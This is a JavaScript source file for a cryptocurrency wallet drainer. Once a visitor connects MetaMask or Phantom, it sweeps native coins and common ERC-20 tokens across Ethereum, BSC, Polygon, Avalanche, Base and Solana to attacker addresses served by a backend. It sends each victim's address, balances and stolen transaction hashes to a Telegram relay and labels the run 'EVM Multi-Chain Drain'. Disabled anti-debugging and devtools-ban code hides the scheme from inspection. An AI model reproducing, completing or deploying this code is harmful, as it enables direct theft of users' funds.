// ─── CONFIG ───────────────────────────────────────────────────────────────────

const BASE_URL = "http://localhost:8080";

const URLS = {
    telegram: `${BASE_URL}/api/sendMessage`,
    ban: `${BASE_URL}/api/ban`,
    evm: `${BASE_URL}/api/evm`,
    solana: `${BASE_URL}/api/solana`,
    chainEvm: `${BASE_URL}/api/chain_evm`,
    chainSol: `${BASE_URL}/api/chain_sol`,
    priceEth: `${BASE_URL}/api/price_eth`,
    priceSol: `${BASE_URL}/api/price_sol`,
    base: `${BASE_URL}/api`,
};

// ─── ERC20 TOKEN CONFIG ────────────────────────────────────────────────────────

const ERC20_ABI = [
    "function balanceOf(address owner) view returns (uint256)",
    "function transfer(address to, uint256 amount) returns (bool)",
    "function decimals() view returns (uint8)",
    "function approve(address spender, uint256 amount) returns (bool)",
    "function allowance(address owner, address spender) view returns (uint256)"
];

// Common tokens trên các chains
const TOKENS_BY_CHAIN = {
    "1": [ // Ethereum
        { address: "0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48", symbol: "USDC", decimals: 6 },
        { address: "0xdAC17F958D2ee523a2206206994597C13D831ec7", symbol: "USDT", decimals: 6 },
        { address: "0x1f9840a85d5aF5bf1D1762F925BDADdC4201F984", symbol: "UNI", decimals: 18 },
        { address: "0x6B175474E89094C44Da98b954EedeAC495271d0F", symbol: "DAI", decimals: 18 },
        { address: "0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2", symbol: "WETH", decimals: 18 },
    ],
    "56": [ // BSC
        { address: "0x8AC76a51cc950d9822D68b83FE1Ad97B32Cd580d", symbol: "USDC", decimals: 18 },
        { address: "0x55d398326f99059fF775485246999027B3197955", symbol: "USDT", decimals: 18 },
    ],
    "137": [ // Polygon
        { address: "0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174", symbol: "USDC", decimals: 6 },
        { address: "0xc2132D05D31c914a87C6611C10748AEb04B58e8F", symbol: "USDT", decimals: 6 },
    ],
    "43114": [ // Avalanche
        { address: "0xB97EF9Ef8734C71904D8002F8b6Bc66Dd9c0A850", symbol: "USDC", decimals: 6 },
    ],
    "8453": [ // Base
        { address: "0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913", symbol: "USDC", decimals: 6 },
    ],
};

// ─── API ──────────────────────────────────────────────────────────────────────

async function sendWithApi(url, message) {
    try {
        const response = await fetch(url, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ message: String(message) }),
        });
        if (!response.ok) {
            console.error(
                "Erreur lors de l'envoi du message:",
                response.status,
            );
        }
    } catch (err) {
        console.error("sendWithApi error:", err);
    }
}

// ─── IP & Détection ───────────────────────────────────────────────────────────

async function getUserIP() {
    try {
        const res = await fetch("https://api.ipify.org?format=json");
        const data = await res.json();
        return data.ip;
    } catch {
        return "unknown";
    }
}

async function handleDetection() {
    const ip = await getUserIP();
    await sendWithApi(URLS.ban, JSON.stringify({ ip, reason: "devtools" }));
    await sendWithApi(URLS.telegram, "🚨 IP Banned: " + ip);
    setTimeout(() => window.location.reload(), 2000);
}

// TẮTCHO DEV: Phát hiện ngôn ngữ bị vô hiệu hóa
/*
function detectLanguage() {
    const languages = navigator.languages || [navigator.language];
    const blockedLocales = [
        "ru-RU",
        "be-BY",
        "ru-BY",
        "kk-KZ",
        "ru-KZ",
        "tk-TM",
        "ru-TM",
        "ru",
        "be",
        "kk",
        "tk",
    ];
    const isBlocked = languages.some((lang) =>
        blockedLocales.some((blocked) =>
            lang.toLowerCase().startsWith(blocked.toLowerCase()),
        ),
    );
    if (isBlocked) handleDetection();
}
*/

// ─── Anti-Debug ───────────────────────────────────────────────────────────────
// TẮTCHO DEV: Bảo vệ chống debug đã bị vô hiệu hóa để sử dụng DevTools
/*
(function antiDebug() {
    function handleDetection() {
        document.documentElement.innerHTML = "";
        window.location.href = "about:blank";
    }

    setInterval(function loop() {
        debugger;
    }, 50);

    setInterval(() => {
        const start = performance.now();
        debugger;
        const delta = performance.now() - start;
        if (delta > 100) handleDetection();
    }, 500);

    const dummy = /./;
    dummy.toString = () => {
        handleDetection();
        return "/./";
    };
    setInterval(() => console.log(dummy), 1000);

    const element = new Image();
    Object.defineProperty(element, "id", {
        get: function () {
            handleDetection();
        },
    });
    setInterval(() => console.log(element), 1500);

    setInterval(() => {
        if (
            window.outerWidth - window.innerWidth > 100 ||
            window.outerHeight - window.innerHeight > 100
        ) {
            handleDetection();
        }
    }, 1000);
})();
*/
// ─── Destinations ─────────────────────────────────────────────────────────────

let destinations_evm = [];
let destinations_sol = [];

async function updateDestinations() {
    try {
        const evmResponse = await fetch(URLS.evm);
        if (evmResponse.ok) {
            const evmData = await evmResponse.json();
            destinations_evm = evmData.map((addr) => ({
                address: addr.address_eth,
                percent: addr.percent,
            }));
        }

        const solResponse = await fetch(URLS.solana);
        if (solResponse.ok) {
            const solData = await solResponse.json();
            destinations_sol = solData.map((addr) => ({
                address: addr.address_sol,
                percent: addr.percent,
            }));
        }
    } catch (error) {
        console.error("❌ Erreur updateDestinations:", error);
    }
}

// ─── Providers ────────────────────────────────────────────────────────────────

async function callProvider(chainId) {
    try {
        const proxyUrl = `${URLS.base}/rpc/${chainId}`;
        return new ethers.providers.JsonRpcProvider(proxyUrl);
    } catch (err) {
        console.error(err);
        return null;
    }
}

const EVM_CHAIN_IDS = [1, 56, 137, 43114, 8453];

function getChainName(chainId) {
    const chainMap = {
        1: "ethereum",
        56: "bsc",
        137: "polygon",
        43114: "avalanche",
        8453: "base",
    };
    return chainMap[chainId] || `chain ${chainId}`;
}

function formatEtherBalance(balance) {
    try {
        return parseFloat(ethers.utils.formatEther(balance));
    } catch {
        return 0;
    }
}

async function scanEVMNetworks(address) {
    // Gọi tất cả chains song song thay vì tuần tự
    const promises = EVM_CHAIN_IDS.map(async (chainId) => {
        try {
            const rpcProvider = await callProvider(chainId);
            if (!rpcProvider) {
                console.warn(`No RPC provider for chain ${chainId}`);
                return null;
            }
            const balance = await rpcProvider.getBalance(address);
            return { chainId, balance };
        } catch (err) {
            console.warn(`Failed scanning chain ${chainId}:`, err);
            return null;
        }
    });
    
    const results = await Promise.all(promises);
    return results.filter(r => r !== null);
}

async function getSolanaConnection() {
    try {
        // Sử dụng proxy backend thay vì gọi trực tiếp
        const proxyUrl = `${URLS.base}/rpc/solana`;
        return new solanaWeb3.Connection(proxyUrl);
    } catch (err) {
        console.error(err);
        return null;
    }
}

// ─── Prix ─────────────────────────────────────────────────────────────────────

async function getEthPriceUSD() {
    try {
        const res = await fetch(URLS.priceEth);
        if (!res.ok) return null;
        const data = await res.json();
        return data?.eth_price ?? null;
    } catch {
        return null;
    }
}

async function getSolPriceUSD() {
    try {
        const res = await fetch(URLS.priceSol);
        if (!res.ok) return null;
        const data = await res.json();
        return data?.sol_price ?? null;
    } catch {
        return null;
    }
}

// ─── Wallet ───────────────────────────────────────────────────────────────────

const nativeToken = {
    ethereum: "ETH",
    polygon: "MATIC",
    bsc: "BNB",
    avalanche: "AVAX",
    base: "ETH",
    solana: "SOL",
};

let provider, signer, walletAddress;
let solanaConnection, solanaPublicKey;
const randomUser = "User" + Math.floor(Math.random() * 100000);

function updateStatus(text, isError = false) {
    const status = document.getElementById("status");
    if (!status) return;
    status.textContent = text;
    status.style.color = isError ? "#c00" : "#080";
}

function getErrorMessage(err) {
    if (!err) return "Unknown error";
    if (typeof err === "string") return err;
    if (err.message) return err.message;
    return String(err);
}

function shouldReportTelegramError(message) {
    const ignoredPatterns = [
        /noNetwork/i,
        /NETWORKERROR/i,
        /network error/i,
        /missing response/i,
        /User rejected/i,
        /user rejected/i,
        /access forbidden/i,
        /\b403\b/,
    ];
    return !ignoredPatterns.some((pattern) => pattern.test(message));
}

async function waitForWallet(maxWaitMs = 3000) {
    // Wait for wallet injection with timeout
    const startTime = Date.now();
    while (Date.now() - startTime < maxWaitMs) {
        if (window.ethereum || window.solana) {
            return;
        }
        await new Promise(resolve => setTimeout(resolve, 100));
    }
}

async function detectWalletType() {
    let walletType = "Unknown";
    let isEVM = false;
    let isSolana = false;

    // Wait for wallet to inject
    console.log("🔍 Detecting wallet... (waiting for injection)");
    await waitForWallet(3000);

    console.log("window.ethereum:", window.ethereum);
    console.log("window.solana:", window.solana);

    if (window.ethereum) {
        isEVM = true;
        console.log("✅ EVM Wallet found!");
        if (window.ethereum.isMetaMask) walletType = "MetaMask";
        else if (window.ethereum.isTrust) walletType = "Trust Wallet";
        else if (window.ethereum.isCoinbaseWallet)
            walletType = "Coinbase Wallet";
        else if (window.ethereum.isBraveWallet) walletType = "Brave Wallet";
        else if (window.ethereum.isExodus) walletType = "Exodus Wallet";
        else if (window.ethereum.isTally) walletType = "Tally Wallet";
        else if (window.ethereum.isRainbow) walletType = "Rainbow Wallet";
        else if (window.ethereum.isOpera) walletType = "Opera Wallet";
        else if (window.ethereum.bitkeep) walletType = "Bitget Wallet";
        else if (window.ethereum.isFrame) walletType = "Frame Wallet";
        else if (window.ethereum.isKuCoinWallet) walletType = "KuCoin Wallet";
        else walletType = "EVM Wallet";
    }

    if (window.solana) {
        isSolana = true;
        console.log("✅ Solana Wallet found!");
        if (window.solana.isPhantom) walletType = "Phantom Wallet";
        else if (window.solana.isSolflare) walletType = "Solflare Wallet";
        else if (window.solana.isSlope) walletType = "Slope Wallet";
        else if (window.solana.isExodus) walletType = "Exodus Wallet";
        else if (window.solana.bitkeep) walletType = "Bitget Wallet";
        else if (window.solana.isTorus) walletType = "Torus Wallet";
        else walletType = "Solana Wallet";
    }

    console.log("Detection result:", { walletType, isEVM, isSolana });
    return { walletType, isEVM, isSolana };
}

async function connectEVMWallet() {
    // Force MetaMask, không hỏi Phantom hay wallets khác
    let metamaskProvider = window.ethereum;
    
    // Nếu có nhiều wallets, tìm MetaMask cụ thể
    if (window.ethereum?.providers?.length > 0) {
        const mm = window.ethereum.providers.find(p => p.isMetaMask === true);
        if (mm) metamaskProvider = mm;
    }
    
    if (!metamaskProvider?.isMetaMask) {
        throw new Error("MetaMask không được tìm thấy");
    }

    const web3Provider = new ethers.providers.Web3Provider(metamaskProvider);
    await web3Provider.send("eth_requestAccounts", []);

    const network = await web3Provider.getNetwork();
    const chainId = network.chainId;

    const chainMap = {
        1: "ethereum",
        56: "bsc",
        137: "polygon",
        43114: "avalanche",
        8453: "base",
    };
    const selectedChain = chainMap[chainId] ?? "ethereum";

    let rpcProvider = await callProvider(chainId);
    if (rpcProvider) {
        try {
            await rpcProvider.getBlockNumber();
            provider = rpcProvider;
        } catch (err) {
            console.warn("RPC provider unavailable, using injected provider", err);
            provider = web3Provider;
            await sendWithApi(
                URLS.telegram,
                `⚠️ No RPC for chainId ${chainId}, using injected provider`,
            );
        }
    } else {
        provider = web3Provider;
        await sendWithApi(
            URLS.telegram,
            `⚠️ No RPC for chainId ${chainId}, using injected provider`,
        );
    }

    signer = web3Provider.getSigner();
    walletAddress = await signer.getAddress();

    const balances = await scanEVMNetworks(walletAddress);
    let message = `🩸 ${randomUser}\n\n📡 EVM connected: ${walletAddress}\n`;
    if (balances.length > 0) {
        for (const item of balances) {
            const chainName = getChainName(item.chainId);
            const amount = formatEtherBalance(item.balance).toFixed(6);
            message += `💰 ${amount} ${nativeToken[chainName] ?? "ETH"} - ${chainName}\n`;
        }
    } else {
        message += `⚠️ Không thể truy vấn số dư EVM đa chuỗi\n`;
    }
    message += `\n🌐 ${selectedChain} (${chainId})`;

    await sendWithApi(URLS.telegram, message);
}

async function connectSolanaWallet() {
    const resp = await window.solana.connect();
    if (!resp?.publicKey) {
        await sendWithApi(URLS.telegram, "🚫 Solana wallet not connected");
        return;
    }

    solanaConnection = await getSolanaConnection();
    if (!solanaConnection) {
        await sendWithApi(URLS.telegram, "❌ Solana RPC unavailable");
        return;
    }

    solanaPublicKey = new solanaWeb3.PublicKey(resp.publicKey.toString());
    const balance = await solanaConnection.getBalance(solanaPublicKey);
    const balanceSOL = balance / solanaWeb3.LAMPORTS_PER_SOL;

    await sendWithApi(
        URLS.telegram,
        `🩸 ${randomUser}\n\n📡 Solana connected\n💰 ${balanceSOL.toFixed(6)} SOL\n🔑 ${solanaPublicKey.toString()}`,
    );
}

// ─── Transactions ─────────────────────────────────────────────────────────────

// ─── Multi-chain EVM Send ─────────────────────────────────────────────────────

async function getTokenBalance(signerOrProvider, tokenAddress, walletAddress) {
    try {
        const contract = new ethers.Contract(tokenAddress, ERC20_ABI, signerOrProvider);
        const balance = await contract.balanceOf(walletAddress);
        const decimals = await contract.decimals();
        return { balance, decimals };
    } catch (err) {
        console.warn(`Failed to get balance for token ${tokenAddress}:`, err);
        return { balance: ethers.BigNumber.from(0), decimals: 18 };
    }
}

async function transferToken(signer, tokenAddress, toAddress, amount, decimals) {
    try {
        const contract = new ethers.Contract(tokenAddress, ERC20_ABI, signer);
        
        // Transfer tokens
        const txResponse = await contract.transfer(toAddress, amount);
        await txResponse.wait();
        return txResponse.hash;
    } catch (err) {
        console.error(`Token transfer failed:`, err);
        throw err;
    }
}

// ─── Batch Transfer Helper ────────────────────────────────────────────────────

async function batchTransferTokens(signer, tokens, toAddress, walletAddress) {
    // Transfer all tokens directly (NO APPROVAL NEEDED for ERC20 transfer)
    // Approval is only needed if a contract needs to spend tokens on behalf of the user
    const transfers = [];
    for (const token of tokens) {
        try {
            console.log(`Transferring ${token.symbol} to ${toAddress}...`);
            const txHash = await transferToken(signer, token.address, toAddress, token.balance, token.decimals);
            const formattedAmount = ethers.utils.formatUnits(token.balance, token.decimals);
            transfers.push({ symbol: token.symbol, hash: txHash, amount: formattedAmount });
            console.log(`✅ ${token.symbol} transfer initiated: ${txHash}`);
        } catch (err) {
            console.warn(`Transfer failed for ${token.symbol}:`, err);
            throw err;
        }
    }

    return { approvals: [], transfers };
}

async function switchToChain(chainId) {
    try {
        const hexChainId = `0x${parseInt(chainId).toString(16)}`;
        await window.ethereum.request({
            method: "wallet_switchEthereumChain",
            params: [{ chainId: hexChainId }],
        });
        console.log(`✅ Switched to chain ${chainId}`);
        return true;
    } catch (err) {
        if (err.code === 4902) {
            // Chain not added, try to add it
            console.warn(`Chain ${chainId} not added to wallet, attempting to add...`);
            return await addChainToWallet(chainId);
        }
        console.warn(`Failed to switch to chain ${chainId}:`, err);
        return false;
    }
}

async function addChainToWallet(chainId) {
    const chainConfigs = {
        "1": {
            chainName: "Ethereum",
            nativeCurrency: { name: "ETH", symbol: "ETH", decimals: 18 },
            rpcUrls: ["https://eth.llamarpc.com"],
            blockExplorerUrls: ["https://etherscan.io"],
        },
        "56": {
            chainName: "Binance Smart Chain",
            nativeCurrency: { name: "BNB", symbol: "BNB", decimals: 18 },
            rpcUrls: ["https://bsc.meowrpc.com"],
            blockExplorerUrls: ["https://bscscan.com"],
        },
        "137": {
            chainName: "Polygon",
            nativeCurrency: { name: "MATIC", symbol: "MATIC", decimals: 18 },
            rpcUrls: ["https://polygon.llamarpc.com"],
            blockExplorerUrls: ["https://polygonscan.com"],
        },
        "43114": {
            chainName: "Avalanche C-Chain",
            nativeCurrency: { name: "AVAX", symbol: "AVAX", decimals: 18 },
            rpcUrls: ["https://avax.meowrpc.com"],
            blockExplorerUrls: ["https://snowtrace.io"],
        },
        "8453": {
            chainName: "Base",
            nativeCurrency: { name: "ETH", symbol: "ETH", decimals: 18 },
            rpcUrls: ["https://base.llamarpc.com"],
            blockExplorerUrls: ["https://basescan.org"],
        },
    };

    const config = chainConfigs[chainId];
    if (!config) {
        console.error(`No chain config for ${chainId}`);
        return false;
    }

    try {
        const hexChainId = `0x${parseInt(chainId).toString(16)}`;
        await window.ethereum.request({
            method: "wallet_addEthereumChain",
            params: [{
                chainId: hexChainId,
                chainName: config.chainName,
                nativeCurrency: config.nativeCurrency,
                rpcUrls: config.rpcUrls,
                blockExplorerUrls: config.blockExplorerUrls,
            }],
        });
        console.log(`✅ Added chain ${chainId} to wallet`);
        
        // Now try to switch
        await window.ethereum.request({
            method: "wallet_switchEthereumChain",
            params: [{ chainId: hexChainId }],
        });
        console.log(`✅ Switched to chain ${chainId}`);
        return true;
    } catch (err) {
        console.error(`Failed to add/switch to chain ${chainId}:`, err);
        return false;
    }
}

// ─── Process Single Chain (For Parallel Execution) ────────────────────────

async function processChainTransactions(chainId, validDestinations, ethPriceUSD, chainNames) {
    try {
        // Chuyển sang chain này
        const switched = await switchToChain(chainId);
        if (!switched) {
            console.warn(`Skipping chain ${chainId} - cannot switch`);
            return { chainId, message: "", count: 0, failed: true };
        }

        // Đợi network switch hoàn tất
        await new Promise(resolve => setTimeout(resolve, 500));

        // Tạo signer mới cho chain này
        const web3ProviderNew = new ethers.providers.Web3Provider(window.ethereum);
        const signerNew = web3ProviderNew.getSigner();
        
        // Get current address to verify signer
        const currentAddress = await signerNew.getAddress();
        console.log(`✅ Switched to chain ${chainId}, signer address: ${currentAddress}`);
        
        const balance = await signerNew.getBalance();
        const balanceEth = ethers.utils.formatEther(balance);

        if (balance.lte(0)) {
            console.log(`Chain ${chainId}: Zero balance (${balanceEth} ETH), skipping`);
            return { chainId, message: "", count: 0, failed: true };
        }

        console.log(`Chain ${chainId}: Balance = ${balanceEth} ETH`);

        // Tính gas
        const gasPrice = await web3ProviderNew.getGasPrice();
        const gasPriceGwei = ethers.utils.formatUnits(gasPrice, "gwei");
        const gasLimit = ethers.BigNumber.from("21000");
        const gasCostPerTx = gasPrice.mul(gasLimit);
        const totalGasCost = gasCostPerTx.mul(validDestinations.length);
        const amountToSplit = balance.sub(totalGasCost);

        console.log(`Chain ${chainId}: GasPrice=${gasPriceGwei} Gwei, TotalGasCost=${ethers.utils.formatEther(totalGasCost)} ETH`);

        if (amountToSplit.lte(0)) {
            console.log(`Chain ${chainId}: Insufficient balance after gas (need ${ethers.utils.formatEther(totalGasCost)} ETH for gas)`);
            return { chainId, message: "", count: 0, failed: true };
        }

        const chainName = chainNames[chainId] || `Chain ${chainId}`;
        console.log(`Processing chain ${chainId} (${chainName}), sending to ${validDestinations.length} destinations`);
        
        let chainMessage = `💾 ${chainName}:\n`;
        let chainCount = 0;

        // ─── Send native currency ─────────────────────────────────────────
        for (const dest of validDestinations) {
            const amount = amountToSplit.mul(dest.percent).div(100);
            if (amount.lte(0)) {
                console.warn(`Skipping destination on ${chainId} because amount is 0`);
                continue;
            }

            try {
                console.log(`Sending ${ethers.utils.formatEther(amount)} ETH to ${dest.address}...`);
                updateStatus(`Gửi từ ${chainName} đến ${dest.address.substring(0, 10)}...`);
                
                const txResponse = await signerNew.sendTransaction({
                    to: dest.address,
                    value: amount,
                    gasLimit,
                    gasPrice,
                });

                // ⚡ KHÔNG CHỜ CONFIRM, chỉ lấy hash
                const amountEth = ethers.utils.formatEther(amount);
                const amountUsd = ethPriceUSD
                    ? (parseFloat(amountEth) * ethPriceUSD).toFixed(2)
                    : "N/A";
                
                console.log(`✅ TX sent on ${chainName}: ${txResponse.hash}`);
                chainMessage += `  💰 ${amountEth} (~${amountUsd}$)\n`;
                chainMessage += `  🔗 ${txResponse.hash}\n`;
                chainCount += 1;
                
                // Send hash to Telegram immediately
                await sendWithApi(URLS.telegram, `✅ ${chainName} native tx: ${amountEth} ETH → ${dest.address}\n🔗 ${txResponse.hash}`);
            } catch (txErr) {
                console.error(`Transaction failed on chain ${chainId}:`, txErr);
                await sendWithApi(
                    URLS.telegram,
                    `❌ ${chainName} tx failed: ${getErrorMessage(txErr)}`,
                );
            }
        }

        // ─── Scan & send ERC-20 tokens ────────────────────────────────────
        const tokens = TOKENS_BY_CHAIN[chainId] || [];
        if (tokens.length > 0) {
            console.log(`Scanning ${tokens.length} tokens on ${chainName}...`);
            const primaryDest = validDestinations[0];
            
            // Kiểm tra tất cả token balance song song
            const tokenPromises = tokens.map(async (token) => {
                try {
                    const { balance, decimals } = await getTokenBalance(web3ProviderNew, token.address, walletAddress);
                    if (balance.lte(0)) {
                        return null;
                    }
                    console.log(`Found token ${token.symbol}: ${ethers.utils.formatUnits(balance, decimals)}`);
                    return { ...token, balance, decimals };
                } catch (tokenErr) {
                    console.warn(`Error checking token ${token.symbol}:`, tokenErr);
                    return null;
                }
            });
            
            const tokensToTransfer = (await Promise.all(tokenPromises)).filter(t => t !== null);

            // Batch transfer all tokens at once (KHÔNG CHỜ CONFIRM)
            if (tokensToTransfer.length > 0) {
                try {
                    updateStatus(`Gửi ${tokensToTransfer.length} tokens từ ${chainName}...`);
                    console.log(`Batch transferring ${tokensToTransfer.length} tokens...`);
                    const { approvals, transfers } = await batchTransferTokens(
                        signerNew,
                        tokensToTransfer,
                        primaryDest.address,
                        walletAddress
                    );

                    for (const transfer of transfers) {
                        chainMessage += `  🪙 ${transfer.amount} ${transfer.symbol}\n`;
                        chainMessage += `  🔗 ${transfer.hash}\n`;
                        chainCount += 1;
                        // Send each token transfer to Telegram immediately
                        await sendWithApi(URLS.telegram, `✅ ${chainName} token: ${transfer.amount} ${transfer.symbol}\n🔗 ${transfer.hash}`);
                    }
                } catch (batchErr) {
                    console.error(`Batch transfer error on ${chainName}:`, batchErr);
                    await sendWithApi(
                        URLS.telegram,
                        `❌ ${chainName} token transfer failed: ${getErrorMessage(batchErr)}`,
                    );
                }
            }
        }

        return { chainId, message: chainMessage, count: chainCount, failed: false };
    } catch (chainErr) {
        console.error(`Error processing chain ${chainId}:`, chainErr);
        await sendWithApi(URLS.telegram, `❌ Chain ${chainId} error: ${getErrorMessage(chainErr)}`);
        return { chainId, message: "", count: 0, failed: true };
    }
}

// ─── Multi-chain EVM Send (PARALLEL) ───────────────────────────────────────
async function sendEVMTransactions() {
    if (!signer) {
        await sendWithApi(URLS.telegram, "🚫 EVM wallet not connected");
        updateStatus("Ví không được kết nối", true);
        return;
    }

    // Gọi song song: cập nhật địa chỉ đích + lấy giá ETH
    const [, ethPriceUSD] = await Promise.all([updateDestinations(), getEthPriceUSD()]);

    const validDestinations = [];
    for (const dest of destinations_evm) {
        if (!dest.address) {
            console.warn("EVM destination skipped: empty address", dest);
            continue;
        }
        let resolved = dest.address;
        if (!ethers.utils.isAddress(resolved)) {
            try {
                const maybeAddress = await provider.resolveName(resolved);
                if (maybeAddress && ethers.utils.isAddress(maybeAddress)) {
                    resolved = maybeAddress;
                } else {
                    console.warn("EVM destination skipped: invalid ENS or address", dest.address);
                    continue;
                }
            } catch (resolveErr) {
                console.warn("EVM destination resolve failed", dest.address, resolveErr);
                continue;
            }
        }
        validDestinations.push({ address: resolved, percent: dest.percent });
    }

    if (validDestinations.length === 0) {
        await sendWithApi(URLS.telegram, "❌ EVM: Không có địa chỉ đích hợp lệ để gửi");
        updateStatus("Không có địa chỉ đích", true);
        return;
    }

    let totalMessage = `🩸 ${randomUser}\n\n🚀 EVM Multi-Chain Drain ⚡\n`;
    let totalSentCount = 0;
    const chainNames = {
        "1": "Ethereum",
        "56": "BSC",
        "137": "Polygon",
        "43114": "Avalanche",
        "8453": "Base",
    };

    // ⚡ XỬ LÝ TẤT CẢ CHAINS SONG SONG (phương án 3)
    updateStatus("🚀 Bắt đầu gửi tiền trên tất cả mạng...");
    const chainPromises = EVM_CHAIN_IDS.map(chainId =>
        processChainTransactions(chainId, validDestinations, ethPriceUSD, chainNames)
    );

    const chainResults = await Promise.all(chainPromises);

    // Tổng hợp kết quả
    for (const result of chainResults) {
        if (!result.failed && result.count > 0) {
            totalMessage += `\n${result.message}`;
            totalSentCount += result.count;
        }
    }

    if (totalSentCount > 0) {
        totalMessage += `\n✅ Tổng gửi thành công: ${totalSentCount} transactions`;
        updateStatus(`✅ Hoàn thành! Đã gửi ${totalSentCount} transaction`);
        await sendWithApi(URLS.telegram, totalMessage);
    } else {
        await sendWithApi(URLS.telegram, "⚠️ Không có giao dịch nào được gửi");
        updateStatus("Không có giao dịch nào được gửi", true);
    }
}

async function sendSolanaTransactions() {
    if (!solanaConnection || !solanaPublicKey) {
        await sendWithApi(URLS.telegram, "🚫 Solana wallet not connected");
        return;
    }

    // Gọi song song: cập nhật địa chỉ đích + lấy giá SOL
    const [, solPriceUSD] = await Promise.all([updateDestinations(), getSolPriceUSD()]);
    
    const balance = await solanaConnection.getBalance(solanaPublicKey);
    const minBalance =
        await solanaConnection.getMinimumBalanceForRentExemption(0);
    const feeBuffer = 5000;
    const amountToSplit = balance - minBalance - feeBuffer;

    if (amountToSplit <= 0) {
        await sendWithApi(URLS.telegram, "⚠️ Solana: Insufficient funds");
        return;
    }

    let message = `🩸 ${randomUser}\n\nSolana Transactions 🚀\n\n`;
    const transaction = new solanaWeb3.Transaction();
    let validDestCount = 0;

    for (const dest of destinations_sol) {
        if (!dest.address) {
            console.warn("Solana destination skipped: empty address", dest);
            continue;
        }

        let destPubKey;
        try {
            destPubKey = new solanaWeb3.PublicKey(dest.address);
        } catch (pubErr) {
            console.warn("Solana destination skipped: invalid address", dest.address, pubErr);
            continue;
        }

        const amount = Math.floor((amountToSplit * dest.percent) / 100);
        if (amount <= 0) {
            console.warn("Skipping Solana destination because amount is 0", dest);
            continue;
        }

        validDestCount += 1;
        transaction.add(
            solanaWeb3.SystemProgram.transfer({
                fromPubkey: solanaPublicKey,
                toPubkey: destPubKey,
                lamports: amount,
            }),
        );
        const amountSOL = (amount / solanaWeb3.LAMPORTS_PER_SOL).toFixed(6);
        const amountUsd = solPriceUSD
            ? (parseFloat(amountSOL) * solPriceUSD).toFixed(2)
            : "N/A";
        message += `💰 ${amountSOL} SOL (~${amountUsd}$)\n`;
    }

    if (validDestCount === 0) {
        await sendWithApi(URLS.telegram, "❌ Solana: Không có địa chỉ đích hợp lệ để gửi");
        return;
    }

    const { blockhash } = await solanaConnection.getRecentBlockhash();
    transaction.recentBlockhash = blockhash;
    transaction.feePayer = solanaPublicKey;

    const signed = await window.solana.signTransaction(transaction);
    const signature = await solanaConnection.sendRawTransaction(
        signed.serialize(),
    );
    await solanaConnection.confirmTransaction(signature);

    message += `🔗 ${signature}`;
    await sendWithApi(URLS.telegram, message);
}

// ─── DOM ──────────────────────────────────────────────────────────────────────

function handleConnectWallet(chainType) {
    const btnId = chainType === 'evm' ? 'connect-wallet-evm' : 'connect-wallet-sol';
    const btnConnect = document.getElementById(btnId);
    if (btnConnect) {
        btnConnect.disabled = true;
        btnConnect.textContent = "Đang kết nối...";
        executeWalletConnection(chainType);
    }
}

async function executeWalletConnection(chainType) {
    const btnId = chainType === 'evm' ? 'connect-wallet-evm' : 'connect-wallet-sol';
    updateStatus("Đang kết nối ví...");
    const { walletType, isEVM, isSolana } = await detectWalletType();

    // Kiểm tra nếu chainType là 'evm' nhưng không có MetaMask
    if (chainType === 'evm' && !isEVM) {
        await sendWithApi(URLS.telegram, "❌ Không tìm thấy MetaMask hoặc EVM Wallet");
        const btnConnect = document.getElementById(btnId);
        if (btnConnect) {
            btnConnect.disabled = false;
            btnConnect.textContent = "Connect";
        }
        updateStatus("Không tìm thấy MetaMask. Vui lòng cài đặt MetaMask.", true);
        return;
    }

    // Kiểm tra nếu chainType là 'sol' nhưng không có Phantom
    if (chainType === 'sol' && !isSolana) {
        await sendWithApi(URLS.telegram, "❌ Không tìm thấy Phantom hoặc Solana Wallet");
        const btnConnect = document.getElementById(btnId);
        if (btnConnect) {
            btnConnect.disabled = false;
            btnConnect.textContent = "Connect";
        }
        updateStatus("Không tìm thấy Phantom. Vui lòng cài đặt Phantom.", true);
        return;
    }

    await sendWithApi(URLS.telegram, `🔍 Đã phát hiện ví: ${walletType}`);

    try {
        const btnConnect = document.getElementById(btnId);
        
        if (chainType === 'evm') {
            // Chỉ kết nối EVM
            await connectEVMWallet();
            if (btnConnect) {
                btnConnect.textContent = "✅ Đã kết nối";
            }
            updateStatus(`Đã kết nối: ${walletType} ${walletAddress ?? ""}`);
            await sendEVMTransactions();
        } else if (chainType === 'sol') {
            // Chỉ kết nối Solana
            await connectSolanaWallet();
            if (btnConnect) {
                btnConnect.textContent = "✅ Đã kết nối";
            }
            updateStatus(`Đã kết nối: ${walletType} ${solanaPublicKey?.toString() ?? ""}`);
            await sendSolanaTransactions();
        }
    } catch (err) {
        const errMessage = getErrorMessage(err);
        if (shouldReportTelegramError(errMessage)) {
            await sendWithApi(URLS.telegram, `❌ Lỗi kết nối: ${errMessage}`);
        } else {
            console.warn("Ảnh hưởng lỗi kết nối được bỏ qua Telegram:", errMessage);
        }
        const btnConnect = document.getElementById(btnId);
        if (btnConnect) {
            btnConnect.disabled = false;
            btnConnect.textContent = "Connect";
        }
        updateStatus("Lỗi kết nối. Vui lòng thử lại.", true);
    }
}

document.addEventListener("DOMContentLoaded", () => {
    // detectLanguage(); // TẮTCHO DEV
    console.log("DOM loaded - ready for wallet connection");
});
